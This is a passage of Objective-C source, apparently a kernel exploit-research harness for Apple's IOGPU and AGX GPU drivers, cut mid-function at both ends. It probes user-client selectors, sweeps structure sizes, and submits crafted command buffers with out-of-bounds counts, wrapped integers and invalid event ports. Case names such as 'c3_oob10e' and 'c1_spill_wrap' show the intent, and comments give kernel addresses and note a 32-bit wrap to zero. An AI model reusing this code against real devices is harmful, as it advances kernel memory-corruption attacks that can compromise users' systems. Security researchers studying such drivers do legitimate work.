        mtlDev = nil;

        // Cross-client addClient check against IOSurfaceRoot
        CFMutableDictionaryRef srM_ac = io->matching("IOSurfaceRoot");
        kp_io_service_t srS_ac = srM_ac ? io->getMatchingService(0, srM_ac) : 0;
        kp_io_connect_t srC_ac = 0;
        if (srS_ac && io->serviceOpen(srS_ac, mach_task_self(), 0, &srC_ac) == KERN_SUCCESS && srC_ac && io->addClient) {
            kern_return_t acG2S = io->addClient(gpuConn, srC_ac);
            kern_return_t acS2G = io->addClient(srC_ac, gpuConn);
            [report appendFormat:@"  IOConnectAddClient(gpu<->sr): gpu2sr=0x%x sr2gpu=0x%x\n", acG2S, acS2G];
            io->serviceClose(srC_ac);
        }
        // Probe IOGPU t=1 selectors (8,32,33,34,42,54) with live shmem handle + sel28 token + liveSid
        uint64_t pShArgs[2] = { 0x4000, 0 }, pShOut[2] = {0}; size_t pShSz = sizeof(pShOut);
        kern_return_t pShKr = io->callMethod(gpuConn, 12, pShArgs, 2, NULL, 0, NULL, NULL, pShOut, &pShSz);
        uint64_t pTok[2] = {0}; uint32_t pTokCnt = 2;
        kern_return_t pTokKr = io->callMethod(gpuConn, 28, NULL, 0, NULL, 0, pTok, &pTokCnt, NULL, NULL);
        if (pShKr == KERN_SUCCESS && pShOut[0]) {
            uint64_t hiVal = pShOut[1] >> 32;
            uint64_t args42[2] = { pShOut[1], hiVal };
            uint64_t out42[2] = {0}; uint32_t out42Cnt = 2;
            kern_return_t k42_sh = io->callMethod(gpuConn, 42, args42, 2, NULL, 0, out42, &out42Cnt, NULL, NULL);
            uint64_t args42_tok[2] = { pTok[0], pTok[1] };
            out42Cnt = 2;
            kern_return_t k42_tk = io->callMethod(gpuConn, 42, args42_tok, 2, NULL, 0, out42, &out42Cnt, NULL, NULL);
            uint64_t args32_sh[2] = { hiVal, 0 }; uint64_t out32[2] = {0}; uint32_t out32Cnt = 2;
            kern_return_t k32_sh = io->callMethod(gpuConn, 32, args32_sh, 2, NULL, 0, out32, &out32Cnt, NULL, NULL);
            kern_return_t k33_sh = io->callMethod(gpuConn, 33, args32_sh, 2, NULL, 0, NULL, NULL, NULL, NULL);
            uint64_t args54[2] = { (uint64_t)liveSid, pShOut[1] };
            uint64_t out54[2] = {0}; uint32_t out54Cnt = 2;
            kern_return_t k54_2 = io->callMethod(gpuConn, 54, args54, 2, NULL, 0, out54, &out54Cnt, NULL, NULL);
            uint64_t args54_1 = (uint64_t)liveSid;
            out54Cnt = 2;
            kern_return_t k54_1 = io->callMethod(gpuConn, 54, &args54_1, 1, NULL, 0, out54, &out54Cnt, NULL, NULL);
            uint64_t out34[2] = {0}; uint32_t out34Cnt = 1;
            kern_return_t k34_idx = (pTokKr == KERN_SUCCESS) ? io->callMethod(gpuConn, 34, &pTok[0], 1, NULL, 0, out34, &out34Cnt, NULL, NULL) : (kern_return_t)0xe00002c7;
            out34Cnt = 1;
            kern_return_t k34_tok = (pTokKr == KERN_SUCCESS) ? io->callMethod(gpuConn, 34, &pTok[1], 1, NULL, 0, out34, &out34Cnt, NULL, NULL) : (kern_return_t)0xe00002c7;
            uint8_t st8In[104] = {0}, st8Out[128] = {0};
            memcpy(st8In, &pTok[1], sizeof(uint64_t));
            memcpy(st8In + 8, &pShOut[1], sizeof(uint64_t));
            uint32_t sid32v = liveSid;
            memcpy(st8In + 16, &sid32v, sizeof(sid32v));
            size_t st8OutSz = sizeof(st8Out);
            kern_return_t k8_96 = io->callMethod(gpuConn, 8, NULL, 0, st8In, 96, NULL, NULL, st8Out, &st8OutSz);
            st8OutSz = sizeof(st8Out);
            kern_return_t k8_104 = io->callMethod(gpuConn, 8, NULL, 0, st8In, 104, NULL, NULL, st8Out, &st8OutSz);
            uint32_t pShObj = 0; KPQueryRegionTopObjID((vm_address_t)pShOut[0], &pShObj, NULL);
            KPReleaseIOGPUShmem(io, gpuConn, (vm_address_t)pShOut[0], pShOut[1], 0x4000, pShObj);
            [report appendFormat:@"  IOGPU t=1 combos(tokKr=0x%x): sel42(sh=0x%x,tk=0x%x) sel32(hi=0x%x) sel33(hi=0x%x) sel34(idx=0x%x,tk=0x%x) sel8(96=0x%x,104=0x%x) sel54(1=0x%x,2=0x%x)\n",
             pTokKr, k42_sh, k42_tk, k32_sh, k33_sh, k34_idx, k34_tok, k8_96, k8_104, k54_1, k54_2];
        }
        // IOGPUDeviceUserClient::sMethods deep queue/resource/submit pipeline (27.0.1->27.2 processKernelCommand/performMappings)
        {
            uint8_t gOut2[536] = {0}, gOut4[32] = {0}, gOut5[16] = {0}, gOut21[48] = {0};
            uint64_t gOut3 = 0, gOut16 = 0; uint32_t gOut17 = 0;
            size_t gs2 = sizeof(gOut2), gs3 = sizeof(gOut3), gs4 = sizeof(gOut4), gs5 = sizeof(gOut5), gs16 = sizeof(gOut16), gs17 = sizeof(gOut17), gs21 = sizeof(gOut21);
            kern_return_t gk2 = io->callMethod(gpuConn, 2, NULL, 0, NULL, 0, NULL, NULL, gOut2, &gs2);
            kern_return_t gk3 = io->callMethod(gpuConn, 3, NULL, 0, NULL, 0, NULL, NULL, &gOut3, &gs3);
            kern_return_t gk4 = io->callMethod(gpuConn, 4, NULL, 0, NULL, 0, NULL, NULL, gOut4, &gs4);
            kern_return_t gk5 = io->callMethod(gpuConn, 5, NULL, 0, NULL, 0, NULL, NULL, gOut5, &gs5);
            kern_return_t gk16 = io->callMethod(gpuConn, 16, NULL, 0, NULL, 0, NULL, NULL, &gOut16, &gs16);
            kern_return_t gk17 = io->callMethod(gpuConn, 17, NULL, 0, NULL, 0, NULL, NULL, &gOut17, &gs17);
            kern_return_t gk21 = io->callMethod(gpuConn, 21, NULL, 0, NULL, 0, NULL, NULL, gOut21, &gs21);
            uint32_t g2w0 = 0, g2w1 = 0, g2w2 = 0;
            memcpy(&g2w0, gOut2, 4); memcpy(&g2w1, gOut2 + 4, 4); memcpy(&g2w2, gOut2 + 8, 4);

            // Sweep sel[6] (s_new_command_queue): stIn >= 0x408, stOut=16
            uint8_t *cqIn = (uint8_t *)calloc(1, 0x700);
            uint8_t cqOut[16] = {0};
            uint32_t cqHitSz = 0, cqId = 0;
            kern_return_t cqKr = (kern_return_t)0xe00002c2;
            uint64_t cqShm = 0;
            if (cqIn) {
                for (size_t qsz = 0x408; qsz <= 0x600; qsz += 8) {
                    memset(cqOut, 0, sizeof(cqOut));
                    size_t cqOutSz = sizeof(cqOut);
                    kern_return_t r = io->callMethod(gpuConn, 6, NULL, 0, cqIn, qsz, NULL, NULL, cqOut, &cqOutSz);
                    if (r != (kern_return_t)0xe00002c2 && r != (kern_return_t)0xe00002c7) {
                        cqHitSz = (uint32_t)qsz;
                        cqKr = r;
                        memcpy(&cqId, cqOut, 4);
                        memcpy(&cqShm, cqOut + 8, 8);
                        break;
                    }
                }
                free(cqIn);
            }

            // Sweep sel[8] (s_new_resource): try type=0x82 (IOSurface-backed) and type=0 (anonymous)
            uint8_t *resIn = (uint8_t *)calloc(1, 256);
            uint8_t *resOut = (uint8_t *)calloc(1, 4096);
            uint32_t resHitInSz = 0, resHitOutSz = 0, resId = 0, resTypeHit = 0;
            uint32_t resId2 = 0, resId3 = 0, resId4 = 0;
            kern_return_t resKr = (kern_return_t)0xe00002be;
            kern_return_t resKr2 = (kern_return_t)0xe00002be;
            kern_return_t resKr3 = (kern_return_t)0xe00002be;
            kern_return_t resKr4 = (kern_return_t)0xe00002be;
            if (resIn && resOut) {
                uint32_t tryTypes[2] = { 0x82U, 0U };
                for (int ti = 0; ti < 2 && resKr != KERN_SUCCESS; ti++) {
                    memset(resIn, 0, 256);
                    uint32_t rType = tryTypes[ti];
                    memcpy(resIn + 0, &rType, 4);
                    if (rType == 0x82U) {
                        uint32_t surfId32 = liveSid;
                        uint32_t plane32 = 0;
                        memcpy(resIn + 0x38, &surfId32, 4);
                        memcpy(resIn + 0x3c, &plane32, 4);
                    } else {
                        uint32_t rFlags = 0x400U;
                        uint64_t rSzVal = 16384;
                        memcpy(resIn + 0x14, &rFlags, 4);
                        memcpy(resIn + 0x28, &rSzVal, 8);
                        memcpy(resIn + 0x48, &rSzVal, 8);
                        memcpy(resIn + 0x50, &rSzVal, 8);
                    }
                    for (size_t rsz = 88; rsz <= 256; rsz += 8) {
                        size_t ro = 4096;
                        kern_return_t r = io->callMethod(gpuConn, 8, NULL, 0, resIn, rsz, NULL, NULL, resOut, &ro);
                        if (r != (kern_return_t)0xe00002c2 && r != (kern_return_t)0xe00002be && r != (kern_return_t)0xe00002c7) {
                            resHitInSz = (uint32_t)rsz;
                            resHitOutSz = (uint32_t)ro;
                            resKr = r;
                            resTypeHit = rType;
                            memcpy(&resId, resOut + 0x24, 4);
                            if (resId == 0) memcpy(&resId, resOut, 4);
                            if (r == KERN_SUCCESS) break;
                        }
                    }
                }
                if (resKr == KERN_SUCCESS && resHitInSz >= 88) {
                    memset(resIn, 0, 256);
                    uint32_t rType2 = 0x82U, surfId32 = liveSid, plane32 = 0;
                    memcpy(resIn + 0, &rType2, 4);
                    memcpy(resIn + 0x38, &surfId32, 4);
                    memcpy(resIn + 0x3c, &plane32, 4);
                    size_t ro2 = 4096;
                    memset(resOut, 0, 4096);
                    resKr2 = io->callMethod(gpuConn, 8, NULL, 0, resIn, resHitInSz, NULL, NULL, resOut, &ro2);
                    if (resKr2 == KERN_SUCCESS) {
                        memcpy(&resId2, resOut + 0x24, 4);
                        if (resId2 == 0) memcpy(&resId2, resOut, 4);
                    }
                    memset(resIn, 0, 256);
                    uint32_t rType3 = 0U, rFlags3 = 0x400U;
                    uint64_t rSzVal3 = 16384;
                    memcpy(resIn + 0, &rType3, 4);
                    memcpy(resIn + 0x14, &rFlags3, 4);
                    memcpy(resIn + 0x28, &rSzVal3, 8);
                    memcpy(resIn + 0x48, &rSzVal3, 8);
                    memcpy(resIn + 0x50, &rSzVal3, 8);
                    size_t ro3 = 4096;
                    memset(resOut, 0, 4096);
                    resKr3 = io->callMethod(gpuConn, 8, NULL, 0, resIn, resHitInSz, NULL, NULL, resOut, &ro3);
                    if (resKr3 == KERN_SUCCESS) {
                        memcpy(&resId3, resOut + 0x24, 4);
                        if (resId3 == 0) memcpy(&resId3, resOut, 4);
                    }
                    // type=3 resource (power-of-2 >= 0x40 at +0x38) required by SetResourceGroups (cmd_id=15)
                    memset(resIn, 0, 256);
                    uint32_t rType4 = 3U, rArg4 = 0x40U;
                    memcpy(resIn + 0, &rType4, 4);
                    memcpy(resIn + 0x38, &rArg4, 4);
                    size_t ro4 = 4096;
                    memset(resOut, 0, 4096);
                    resKr4 = io->callMethod(gpuConn, 8, NULL, 0, resIn, resHitInSz, NULL, NULL, resOut, &ro4);
                    if (resKr4 == KERN_SUCCESS) {
                        memcpy(&resId4, resOut + 0x24, 4);
                        if (resId4 == 0) memcpy(&resId4, resOut, 4);
                    }
                }
            }
            if (resIn) free(resIn);
            if (resOut) free(resOut);

            // Create notification queue via sel[14] and bind to cqId via sel[24] before sel[25] (s_submit_command_buffers)
            uint64_t nqOut[2] = {0}; size_t nqOutSz = sizeof(nqOut);
            uint64_t nqArgs[2] = { 0x1000ULL, 1ULL };
            kern_return_t nqKr = io->callMethod(gpuConn, 14, nqArgs, 2, NULL, 0, NULL, NULL, nqOut, &nqOutSz);
            uint32_t nqId = (nqKr == KERN_SUCCESS) ? (uint32_t)(nqOut[1] & 0xffffffffULL) : 0;
            kern_return_t setNqKr = (kern_return_t)0xe00002c7;
            if (cqKr == KERN_SUCCESS && cqId != 0 && nqKr == KERN_SUCCESS && nqId != 0) {
                uint64_t snqArgs[2] = { (uint64_t)cqId, (uint64_t)nqId };
                setNqKr = io->callMethod(gpuConn, 24, snqArgs, 2, NULL, 0, NULL, NULL, NULL, NULL);
            }

            // Allocate cmdShm + segShm via sel[12] and submit via sel[25] (s_submit_command_buffers)
            uint32_t subHitSz = 0;
            kern_return_t subKr = (kern_return_t)0xe00002c7;
            uint64_t subOutSc = 0;
            kern_return_t subAgxKr[6] = {
                (kern_return_t)0xe00002c7, (kern_return_t)0xe00002c7, (kern_return_t)0xe00002c7,
                (kern_return_t)0xe00002c7, (kern_return_t)0xe00002c7, (kern_return_t)0xe00002c7
            };
            uint32_t agxNqSt[6] = { 0xffffffffU, 0xffffffffU, 0xffffffffU, 0xffffffffU, 0xffffffffU, 0xffffffffU };
            uint64_t nqM0 = 0, nqM1 = 0, nqM2 = 0;
            uint64_t nqQ0 = 0, nqQ1 = 0, nqQ2 = 0;
            vm_size_t nqRegSz = 0;
            NSMutableArray<NSString *> *c2Res = [NSMutableArray array];
            NSMutableArray<NSString *> *kcRes = [NSMutableArray array];
            if (cqKr == KERN_SUCCESS && cqId != 0) {
                uint64_t sArgs[2] = { 0x4000, 0 };
                uint64_t cmdShm[2] = {0}, segShm[2] = {0};
                size_t cmdSz = sizeof(cmdShm), segSz = sizeof(segShm);
                kern_return_t c1 = io->callMethod(gpuConn, 12, sArgs, 2, NULL, 0, NULL, NULL, cmdShm, &cmdSz);
                kern_return_t c2 = io->callMethod(gpuConn, 12, sArgs, 2, NULL, 0, NULL, NULL, segShm, &segSz);
                if (c1 == KERN_SUCCESS && c2 == KERN_SUCCESS && cmdShm[0] && segShm[0]) {
                    uint32_t *kCmd = (uint32_t *)(uintptr_t)cmdShm[0];
                    uint32_t *kSeg = (uint32_t *)(uintptr_t)segShm[0];
                    // 1) IOGPU cmd_id=1 (kernel log marker, 24B) + populated IOGPUSegmentListHeader
                    memset(kCmd, 0, 0x1000);
                    memset(kSeg, 0, 0x1000);
                    kCmd[0] = 1; kCmd[1] = 24; kCmd[2] = 0; kCmd[3] = 4;
                    memcpy(&kCmd[4], "kp5\0", 4);
                    uint32_t kEnd = 24;
                    kSeg[0] = 1;     // +0x00 listID
                    kSeg[2] = 1;     // +0x08 numSegments (>= 1 required by fn#1642)
                    kSeg[6] = 0;     // +0x18 seg[0].commandBufferStartOffset
                    kSeg[7] = kEnd;  // +0x1c seg[0].commandBufferEndOffset
                    kSeg[8] = 0;     // +0x20 seg[0].kernelCommandSize
                    kSeg[11] = 0;    // +0x2c seg[0].resourceGroupCount
                    uint8_t *cbIn = (uint8_t *)calloc(1, 512);
                    if (cbIn) {
                        uint32_t cmdShmId = (uint32_t)(cmdShm[1] >> 32);
                        uint32_t segShmId = (uint32_t)(segShm[1] >> 32);
                        memcpy(cbIn + 0, &cmdShmId, 4);
                        memcpy(cbIn + 4, &segShmId, 4);
                        memcpy(cbIn + 16, &kEnd, 4);
                        for (size_t cbs = 0x18; cbs <= 0x120; cbs += 8) {
                            uint64_t sc25[4] = { (uint64_t)cqId, 0, 1, (uint64_t)cbs };
                            uint32_t oc25 = 1;
                            uint64_t out25 = 0;
                            kern_return_t sr = io->callMethod(gpuConn, 25, sc25, 4, cbIn, cbs, &out25, &oc25, NULL, NULL);
                            if (sr != (kern_return_t)0xe00002c2 && sr != (kern_return_t)0xe00002c7) {
                                subHitSz = (uint32_t)cbs;
                                subKr = sr;
                                subOutSc = out25;
                                break;
                            }
                        }
                        usleep(5000);
                        if (nqKr == KERN_SUCCESS && nqOut[0]) {
                            const uint64_t *nqp = (const uint64_t *)(uintptr_t)nqOut[0];
                            nqM0 = nqp[0]; nqM1 = nqp[1]; nqM2 = nqp[2];
                        }
                        // 2) AGX cmd_id=0x10000 across cmd_types {0, 1, 2, 3, 6, 7} (fresh cq per type so 0x106 doesn't poison later submits)
                        if (subHitSz > 0) {
                            const uint32_t agxTypes[6] = { 0U, 1U, 2U, 3U, 6U, 7U };
                            const uint32_t agxDataBytes[6] = { 0x40U, 0x9a8U, 0x488U, 0x268U, 0x40U, 0x9a8U };
                            uint8_t *cqTmpIn = (uint8_t *)calloc(1, cqHitSz ? cqHitSz : 0x408);
                            for (int ai = 0; ai < 6; ai++) {
                                uint32_t qIdTmp = cqId;
                                BOOL createdTmp = NO;
                                if (cqTmpIn && cqHitSz >= 0x408) {
                                    uint8_t cqTmpOut[16] = {0};
                                    size_t cqTmpOutSz = sizeof(cqTmpOut);
                                    if (io->callMethod(gpuConn, 6, NULL, 0, cqTmpIn, cqHitSz, NULL, NULL, cqTmpOut, &cqTmpOutSz) == KERN_SUCCESS) {
                                        uint32_t qNew = 0;
                                        memcpy(&qNew, cqTmpOut, 4);
                                        if (qNew != 0) {
                                            qIdTmp = qNew;
                                            createdTmp = YES;
                                            if (nqKr == KERN_SUCCESS && nqId != 0) {
                                                uint64_t snqTmp[2] = { (uint64_t)qIdTmp, (uint64_t)nqId };
                                                io->callMethod(gpuConn, 24, snqTmp, 2, NULL, 0, NULL, NULL, NULL, NULL);
                                            }
                                        }
                                    }
                                }
                                uint32_t prevTail = (nqKr == KERN_SUCCESS && nqOut[0]) ? ((const uint32_t *)(uintptr_t)nqOut[0])[2] : 0;
                                memset((void *)(uintptr_t)cmdShm[0], 0, 0x1000);
                                uint32_t dataBytes = agxDataBytes[ai];
                                uint32_t sliceBytes = dataBytes;
                                uint32_t ctype = agxTypes[ai];
                                uint32_t totalBytes = 8U + 0xc0U + sliceBytes;
                                uint32_t *ac = (uint32_t *)(uintptr_t)cmdShm[0];
                                ac[0] = 0x10000U;
                                ac[1] = totalBytes;
                                uint8_t *desc = (uint8_t *)(uintptr_t)(cmdShm[0] + 8);
                                memcpy(desc + 0x9c, &sliceBytes, 4);
                                memcpy(desc + 0xa0, &ctype, 4);
                                kEnd = totalBytes;
                                kSeg[2] = 1;
                                kSeg[6] = 0;
                                kSeg[7] = kEnd;
                                kSeg[8] = 0;
                                kSeg[11] = 0;
                                if (ctype == 2U) {
                                    uint32_t noRes = 0xffffffffU;
                                    memcpy((uint8_t *)cmdShm[0] + 8 + 0xc0 + 0x388, &noRes, 4);
                                } else if (ctype == 3U) {
                                    uint32_t noRes = 0xffffffffU;
                                    memcpy((uint8_t *)cmdShm[0] + 8 + 0xc0 + 0x254, &noRes, 4);
                                }
                                memcpy(cbIn + 16, &kEnd, 4);
                                uint64_t sc25b[4] = { (uint64_t)qIdTmp, 0, 1, (uint64_t)subHitSz };
                                uint32_t oc25b = 1;
                                uint64_t out25b = 0;
                                subAgxKr[ai] = io->callMethod(gpuConn, 25, sc25b, 4, cbIn, subHitSz, &out25b, &oc25b, NULL, NULL);
                                usleep(3000);
                                if (nqKr == KERN_SUCCESS && nqOut[0]) {
                                    KPReadIODataQueueEntries(nqOut[0], prevTail, NULL, NULL, &agxNqSt[ai], NULL, NULL, NULL);
                                }
                                if (createdTmp) {
                                    uint64_t delTmp = (uint64_t)qIdTmp;
                                    io->callMethod(gpuConn, 7, &delTmp, 1, NULL, 0, NULL, NULL, NULL, NULL);
                                }
                            }
                            if (cqTmpIn) free(cqTmpIn);
                        }
                        // 3) AGX cmd_type=2/3/6/1/7 branch & IKOT 0x26 IOSurfaceSharedEvent (sel=36) probes
                        uint32_t evPort26 = 0;
                        uint32_t evPort36 = 0;
                        uint64_t evId36 = 0;
                        kern_return_t evPortKr = (kern_return_t)0xe00002c7;
                        kern_return_t evPort36Kr = (kern_return_t)0xe00002c7;
                        kern_return_t evLuKr = (kern_return_t)0xe00002c7;
                        kern_return_t ev32Kr = (kern_return_t)0xe00002c7;
                        uint32_t evSidUsed = liveSid;
                        IOSurfaceRef evFreshSurf = NULL;
                        kp_io_connect_t srEvConn = 0;
                        if (srS_ac && liveSid != 0) {
                            if (io->serviceOpen(srS_ac, mach_task_self(), 0, &srEvConn) == KERN_SUCCESS && srEvConn) {
                                uint64_t evShmVa = 0; uint32_t evShmCnt = 1;
                                ev32Kr = io->callMethod(srEvConn, 32, NULL, 0, NULL, 0, &evShmVa, &evShmCnt, NULL, NULL);
                                uint64_t luEvIn = (uint64_t)liveSid;
                                uint8_t *luEvOut = (uint8_t *)calloc(1, 0xc68);
                                size_t luEvOutSz = 0xc68;
                                if (luEvOut) {
                                    evLuKr = io->callMethod(srEvConn, 4, &luEvIn, 1, NULL, 0, NULL, NULL, luEvOut, &luEvOutSz);
                                    if (evLuKr != KERN_SUCCESS) {
                                        NSDictionary *evProps = @{
                                            (__bridge NSString *)kIOSurfaceWidth: @64,
                                            (__bridge NSString *)kIOSurfaceHeight: @64,
                                            (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                                            (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
                                        };
                                        evFreshSurf = IOSurfaceCreate((__bridge CFDictionaryRef)evProps);
                                        if (evFreshSurf) {
                                            evSidUsed = IOSurfaceGetID(evFreshSurf);
                                            luEvIn = (uint64_t)evSidUsed;
                                            luEvOutSz = 0xc68;
                                            memset(luEvOut, 0, 0xc68);
                                            evLuKr = io->callMethod(srEvConn, 4, &luEvIn, 1, NULL, 0, NULL, NULL, luEvOut, &luEvOutSz);
                                        }
                                    }
                                    free(luEvOut);
                                }
                                uint64_t evIn0[2] = { (uint64_t)evSidUsed, 0ULL };
                                uint64_t evOut0 = 0;
                                uint32_t evOutCnt0 = 1;
                                evPortKr = io->callMethod(srEvConn, 35, evIn0, 2, NULL, 0, &evOut0, &evOutCnt0, NULL, NULL);
                                if (evPortKr == KERN_SUCCESS && evOut0) evPort26 = (uint32_t)(evOut0 & 0xffffffffULL);

                                // sel=36(opts<=3) allocates IOSurfaceSharedEvent -> scalarOut[0]=IKOT 0x26 port, scalarOut[1]=eventID
                                uint64_t s36In = 0ULL;
                                uint64_t s36Out[2] = {0, 0};
                                uint32_t s36OutCnt = 2;
                                evPort36Kr = io->callMethod(srEvConn, 36, &s36In, 1, NULL, 0, s36Out, &s36OutCnt, NULL, NULL);
                                if (evPort36Kr == KERN_SUCCESS && s36Out[0]) {
                                    evPort36 = (uint32_t)(s36Out[0] & 0xffffffffULL);
                                    evId36 = s36Out[1];
                                }
                            }
                        }
                        if (subHitSz > 0) {
                            const char *c2Names[27] = {
                                "c2_cnt1", "c2_max1", "c2_oob10e", "c2_hi15",
                                "c3_cnt1", "c3_oob10e", "c3_wrap2c", "c3_wrap30",
                                "c3_res_oob", "c3_res_wrap",
                                "c3_f252_1", "c3_f252_oob", "c6_nonzero", "c1_probe",
                                "c6_sig_only", "c6_wait_zero", "c1_grid", "c1_grid_ext",
                                "c7_nested_c1", "c7_nested_c1_grid", "c6_evport_0",
                                "c6_wait_one", "c6_evport_oob", "c1_grid_res",
                                "c1_spill_1", "c1_spill_oob", "c1_spill_wrap"
                            };
                            uint8_t *cqTmpIn = (uint8_t *)calloc(1, cqHitSz ? cqHitSz : 0x408);
                            for (int ci = 0; ci < 27; ci++) {
                                uint32_t qIdTmp = cqId;
                                BOOL createdTmp = NO;
                                if (cqTmpIn && cqHitSz >= 0x408) {
                                    uint8_t cqTmpOut[16] = {0};
                                    size_t cqTmpOutSz = sizeof(cqTmpOut);
                                    if (io->callMethod(gpuConn, 6, NULL, 0, cqTmpIn, cqHitSz, NULL, NULL, cqTmpOut, &cqTmpOutSz) == KERN_SUCCESS) {
                                        uint32_t qNew = 0;
                                        memcpy(&qNew, cqTmpOut, 4);
                                        if (qNew != 0) {
                                            qIdTmp = qNew;
                                            createdTmp = YES;
                                            if (nqKr == KERN_SUCCESS && nqId != 0) {
                                                uint64_t snqTmp[2] = { (uint64_t)qIdTmp, (uint64_t)nqId };
                                                io->callMethod(gpuConn, 24, snqTmp, 2, NULL, 0, NULL, NULL, NULL, NULL);
                                            }
                                        }
                                    }
                                }
                                memset((void *)(uintptr_t)cmdShm[0], 0, 0x2000);
                                memset((void *)(uintptr_t)segShm[0], 0, 0x200);
                                uint32_t prevTail = 0;
                                if (nqKr == KERN_SUCCESS && nqOut[0]) {
                                    prevTail = ((const volatile uint32_t *)(uintptr_t)nqOut[0])[2];
                                }
                                uint32_t ctype = 2U;
                                uint32_t dataBytes = 0x488U;
                                uint32_t tailBytes = 0U;
                                if (ci >= 4 && ci <= 11) {
                                    ctype = 3U;
                                    dataBytes = 0x268U;
                                } else if (ci == 12 || ci == 14 || ci == 15 || ci == 20 || ci == 21 || ci == 22) {
                                    ctype = 6U;
                                    dataBytes = 0x40U;
                                } else if (ci == 13 || ci == 16 || ci == 17 || ci == 23 || ci == 24 || ci == 25 || ci == 26) {
                                    ctype = 1U;
                                    dataBytes = 0x9a8U;
                                } else if (ci == 18 || ci == 19) {
                                    ctype = 7U;
                                    // 0xfffffff0083d2ca0 enforces inner ctype == 1 (0x9a8B) inside sliceStream ([x19+0xd0])
                                    dataBytes = 0x9a8U + 0xc0U + 0x9a8U;
                                }
                                uint32_t sliceBytes = dataBytes;
                                uint32_t totalBytes = 8U + 0xc0U + sliceBytes + tailBytes;
                                uint32_t *ac = (uint32_t *)(uintptr_t)cmdShm[0];
                                ac[0] = 0x10000U;
                                ac[1] = totalBytes;
                                uint8_t *desc = (uint8_t *)(uintptr_t)(cmdShm[0] + 8);
                                memcpy(desc + 0x9c, &sliceBytes, 4);
                                memcpy(desc + 0xa0, &ctype, 4);
                                uint8_t *cmdData = desc + 0xc0;
                                if (ctype == 2U) {
                                    uint32_t noRes = 0xffffffffU;
                                    memcpy(cmdData + 0x388, &noRes, 4);
                                    uint32_t *counts = (uint32_t *)(cmdData + 0x23c);
                                    if (ci == 0) {
                                        counts[1] = 1U;
                                    } else if (ci == 1) {
                                        counts[1] = 0x10dU;
                                    } else if (ci == 2) {
                                        counts[1] = 0x10eU;
                                    } else {
                                        for (int bi = 1; bi < 16; bi++) counts[bi] = 0x10dU;
                                    }
                                } else if (ctype == 3U) {
                                    // AGX_cmd3_parser (0xfffffff00834cc1c) + fn#531 (0xfffffff008344428):
                                    // +0x104=field_2c, +0x108=field_30, +0x10c=counts[0..15], +0x14d|=1, +0x1f5|=1 -> w3=1
                                    uint32_t noRes = 0xffffffffU;
                                    memcpy(cmdData + 0x254, &noRes, 4);
                                    cmdData[0x14d] |= 0x01U;
                                    cmdData[0x1f5] |= 0x01U;
                                    if (ci == 10 || ci == 11) {
                                        cmdData[0x252] |= 0x01U;
                                    }
                                    uint32_t *counts = (uint32_t *)(cmdData + 0x10c);
                                    if (ci == 4 || ci == 10) {
                                        counts[1] = 1U;
                                    } else if (ci == 5 || ci == 8 || ci == 11) {
                                        counts[1] = 0x10eU;
                                    } else if (ci == 6 || ci == 9) {
                                        counts[1] = 1U;
                                        uint32_t v2c = 0x200000U;
                                        memcpy(cmdData + 0x104, &v2c, 4);
                                    } else {
                                        counts[1] = 1U;
                                        uint32_t v28 = 1U, v30 = 0x400000U;
                                        memcpy(cmdData + 0x100, &v28, 4);
                                        memcpy(cmdData + 0x108, &v30, 4);
                                    }
                                } else if (ctype == 6U) {
                                    // 0xfffffff0083440d4 dispatches wait (+0x00/+0x18) then signal (+0x08/+0x1c) on IOSurfaceSharedEvent (sel=36)
                                    uint64_t val0 = (ci == 15) ? 0ULL : ((ci == 22) ? 0xffffffffffffffffULL : 1ULL);
                                    uint64_t val1 = (ci == 12) ? 1ULL : ((ci == 14) ? 1ULL : ((ci == 15) ? 2ULL : ((ci == 21) ? 3ULL : (evId36 ? evId36 : 1ULL))));
                                    uint64_t val2 = 1ULL;
                                    uint32_t p36 = (ci == 12 || ci == 14) ? 0U : evPort36;
                                    uint32_t p36b = (ci == 12) ? 1U : ((ci == 20) ? 0U : evPort36);
                                    memcpy(cmdData + 0x00, &val0, 8);
                                    memcpy(cmdData + 0x08, &val1, 8);
                                    memcpy(cmdData + 0x10, &val2, 8);
                                    memcpy(cmdData + 0x18, &p36, 4);
                                    memcpy(cmdData + 0x1c, &p36b, 4);
                                } else if (ctype == 1U) {
                                    uint32_t one = 1U;
                                    memcpy(cmdData + 0x00, &one, 4);
                                    if (ci == 16 || ci == 17 || ci == 23 || ci == 24 || ci == 25 || ci == 26) {
                                        uint32_t noRes = 0xffffffffU;
                                        memcpy(cmdData + 0x24c, &noRes, 4);
                                        memcpy(cmdData + 0x254, &noRes, 4);
                                        memcpy(cmdData + 0x638, &noRes, 4);
                                        memcpy(cmdData + 0x640, &noRes, 4);
                                        uint32_t tgSz = 64U;
                                        memcpy(cmdData + 0x234, &tgSz, 4);
                                        // 0xfffffff0083b08f4 copies 0x60B from cmdData+0x818..0x878 into state+0x40..0x9f;
                                        // [state+0x98] (cmdData+0x870) must be non-zero for vt+0x90 (0xfffffff0083b0ab8)
                                        uint32_t dims[24] = {
                                            64U, 64U, 1U, 1U,  1U, 1U, 1U, 1U,
                                            1U,  1U,  1U, 1U,  1U, 1U, 1U, 1U,
                                            1U,  1U,  1U, 1U,  8U, 8U, 1U, 1U
                                        };
                                        memcpy(cmdData + 0x818, dims, sizeof(dims));
                                        if (ci == 17 || ci == 23 || ci == 24 || ci == 25 || ci == 26) {
                                            // 0xfffffff0083b0948 enforces (cmdData[0x240] ^ cmdData[0x7b8]) & 1 == 0
                                            // 0xfffffff0083b08cc -> parsed[0x1b9] from cmdData[0x888] (& 1), required by 0xfffffff008343048 (else st=0xc)
                                            cmdData[0x240] |= 0x01U;
                                            cmdData[0x7b8] |= 0x01U;
                                            cmdData[0x888] |= 0x01U;
                                        }
                                        if (ci == 24) {
                                            uint32_t *c1Counts = (uint32_t *)(cmdData + 0xc8 + 0x34);
                                            c1Counts[1] = 1U;
                                        } else if (ci == 25) {
                                            uint32_t f28 = 15U, f2c = 0x40000000U;
                                            memcpy(cmdData + 0xc8 + 0x28, &f28, 4);
                                            memcpy(cmdData + 0xc8 + 0x2c, &f2c, 4);
                                            uint32_t *c1Counts = (uint32_t *)(cmdData + 0xc8 + 0x34);
                                            c1Counts[15] = 0x10dU;
                                        } else if (ci == 26) {
                                            // 27.0.1 fn#425: t1[15]=0x400000, t2[15]=1 -> w1=0x100+(0x180<<1)=0x400 -> 32-bit w10 wraps to 0
                                            uint32_t f28 = 15U, f2c = 0x180U;
                                            memcpy(cmdData + 0xc8 + 0x28, &f28, 4);
